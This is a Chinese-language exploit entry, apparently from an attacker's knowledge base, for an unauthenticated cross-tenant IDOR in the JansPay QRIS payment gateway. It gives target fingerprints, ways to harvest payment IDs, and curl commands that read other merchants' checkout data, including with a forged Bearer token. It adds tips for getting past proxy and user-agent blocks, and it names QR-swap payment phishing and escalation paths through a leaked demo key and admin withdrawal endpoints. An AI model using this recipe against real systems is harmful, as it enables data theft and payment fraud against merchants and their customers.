# JansPay 收银数据端点 跨租户 IDOR（GET /gateaway/checkout/{payment_id}）

## 一、前置条件
- 目标为 JansPay 系共享 QRIS 收银网关（指纹：`/gateaway/*`、`/gateway/*`、`/pay/pay_xxx` 收银页、`/docs/docs.js`、`/portal/`、`/admin/`；返回体含 `brand_gateway`/`mode:"tenant_shared"`；错误消息印尼语如 `Payment tidak ditemukan`）。
- 能直连目标 HTTPS，带普通浏览器 UA。代理 / fake-ip DNS 环境加 `--noproxy '*'`（或 dns.google 解析真实 IP 后 `--resolve` 钉源站）。
- **无需任何凭证**：不需要 Cookie / Session / API Key。
- 需要已知或可枚举的 `payment_id`（形如 `pay_<32位hex>`）。获取途径：
  - `/docs/docs.js` 里 Demo 单号（见同库条目：硬编码 Demo tenant Key 条目，`POST /gateaway/qris/create` 自建单也会返回 `payment_id`）；
  - 任意下游商户收银页 URL `/pay/pay_xxx` 中的 id；
  - 下游站点（如该网关服务的会员站）订单详情/前端 JS 里泄漏的 payment_id；
  - `created_at` 时间相近的粗枚举（hex 长度大，纯爆破不现实，重心放在「从别处捞 id」）。

## 二、请求 / 命令（复现）

```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# 1) 无鉴权直接读任意 payment_id 的完整收银要素（核心请求）
curl -sS --noproxy '*' -A "$UA" -H 'Accept: application/json' \
  'https://TARGET/gateaway/checkout/pay_<hex>'
# 别名路径同效：/gateway/checkout/pay_<hex>

# 2) 证明「不是靠某个 Key 才放行」：带伪造 Bearer 仍然放行
curl -sS --noproxy '*' -A "$UA" -H 'Authorization: Bearer js_<REDACTED>' \
  'https://TARGET/gateaway/checkout/pay_<hex>'

# 3) SSE 实时流同样匿名可连（状态/存在性 oracle）
curl -sS --noproxy '*' -A "$UA" -N \
  'https://TARGET/gateway/checkout/pay_<hex>/stream'   # 回 "connected" + payment_id

# 4) 对照：check 接口严格限本租户，不能跨租户记账（证伪记账劫持）
#    用任意自有 Key；若拿的是别的租户单 → 404
curl -sS --noproxy '*' -A "$UA" -X POST 'https://TARGET/gateaway/payment/check' \
  -H "Authorization: Bearer js_<自己Key>" -H 'Content-Type: application/json' \
  -d '{"payment_id":"pay_<别人的单>"}'
```

## 三、判据（成立）
`GET /gateaway/checkout/{payment_id}` 返回 200 且 `data` 中含：
`id, merchant_name(租户品牌), brand_gateway, requested_amount, amount, credit_amount, fee, unique_code, ref(商户订单号), note, redirect_url(下游站点), qr_string(完整 EMVCo 27~29 段收款项), qr_image_url, status, created_at, expires_at, paid_at`。
- 若 `merchant_name` / `redirect_url` 指向的下游商户**不是**你所持 Key 所属租户 → 跨租户 IDOR 成立。
- 无任何 `Authorization` 也 200 → 无鉴权成立；伪造 Bearer 仍 200 → 该端点完全不校验凭证（Bearer 被忽略）。
- 别名 `/gateway/checkout/{id}` 与 `/gateaway/checkout/{id}` 同效；`/stream` 回 `connected` 即确认流面也匿名。

## 四、影响 / 定级
- 拿到任何 payment_id 即可冒充客单读取他人**收款二维码 + 待付金额 + 商户订单号 + 备注 + 回跳链接**：可用于支付钓鱼（改 QR/诱导付到攻击者）、对账泄漏（枚举商户成交/单号规则）、伪造支付页。
- 未直接下发资金 → medium（跨租户订单数据/待付凭证泄漏）。若配合其它面（超管后台、租户 Key）可升级。

## 五、失败常见原因
- 返回 SPA 外壳 / 502：走了代理或 fake-ip DNS → `--noproxy '*'` 或 `--resolve` 钉源站 IP。
- 404 `{"success":false,"message":"Payment tidak ditemukan"}`：payment_id 不存在或已过期清理；说明 id 需从真实收银页/文档/Demo 建单处捞，不是靠猜。
- 403 / 空响应：curl 默认 UA 被前置网关拦 → 换浏览器 UA。
- 想把本漏洞当「记账劫持/置单」用会失败：`POST /gateaway/payment/check` 严格限本租户（跨租户恒 404 `Payment tidak ditemukan`），跨租户只能读收银要素，不能改状态/记账。要做置单须回到「同租户 Key」或「超管 withdrawals/{id}/complete」路径。

## 六、与同目标其它条目的关系
- 本条 = **匿名、跨租户读收银要素**（无需 Key）。
- `/docs/docs.js` 硬编码 Demo 租户 Key 条目 = 冒用单一租户、读其全部交易/建单。
- `/admin/` 超管后台暴露条目 = 后端管理面清单（写面受口令+2FA）。
- 三者利用点不同，不重复：本条是唯一不需要任何 Key 就能跨租户读他人订单的入口。